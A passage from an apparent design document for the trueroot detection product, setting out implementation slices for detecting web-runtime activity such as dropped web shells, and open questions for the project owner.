1. **Slice 1, the smallest that proves the idea:** the two bits, WEB_SPAWN derivation, the orphan trigger change, seeding parity, catalogue support for WEB_RUNTIME (exe and basename, `/usr/sbin`), tag names in events, the Sigma `Tags` field, and the marker rule. **Kill tests K-W1 and K-W2, audit only.** No contract change (bits only), no new kernel program, a few bit operations on exec (the verified count is measured, not assumed). After it, every exec a web runtime makes is selectable and alerts carry "from the web runtime".
2. **Slice 2:** `.web` rules on the foreign-credential and persistence classes, `web.appcfg`, service homes, `persist.php` and the FIM set. TOML plus the homes change. K-W7, and the config half of K-W3.
3. **Slice 3:** the burst detector (userspace). K-W5. Then a week of audit on a real PHP site.
4. **Slice 4:** units (`WEB_UNITS`) for java and node, and `web_session` (the contract bump, which also unblocks slice 6).
5. **Slice 5:** the `file_exec` hook bit and `exec.web-deny` (S1), the docroot classes, then the name-suffix predicate (S2). K-W2 deny half, K-W3.
6. **Slice 6:** egress learning and rule (after W4 13a). K-W4.
7. **Slice 7:** auto-response (after W5's kernel programs, plus the `SessionMark` tag filter). K-W6.

Phase 3 (trust handoff) should take the dropped-web-shell case as its first consumer: php-fpm opening a file written by a WEB lineage.

## 8. Open for the owner

1. **Scope:** spec §1 frames trueroot as a desktop EDR. Is a server web profile in scope for v1, or is it a post-v1 profile? Every slice above assumes yes.
2. **Where to soak:** the dogfood server runs no web runtime. After its audit week (about 2026-12-09), may a test PHP site be installed there? Or should a second host be used?
3. **Deploys out of the web lineage:** accept it as a stated operator requirement (§5.2) instead of an allowlist the kernel cannot express?
4. **Contract change:** `web_session` in `TaskLineage` (layout and `RAW_VERSION` bump), and a tag filter in `SessionMark._pad`. Accept for slice 4?
5. **Auto-kill:** the two-signal rule in §5.6 behind `web_auto_kill`, default off. Acceptable, or alert-only until a soak shows zero false triggers?
6. **The orphan trigger change** also stops reparented PKG_MANAGER-only processes becoming ORPHAN_OF (§5.1). Intended?
7. **Containers** stay out of scope, though most modern web apps run in them. Confirm.
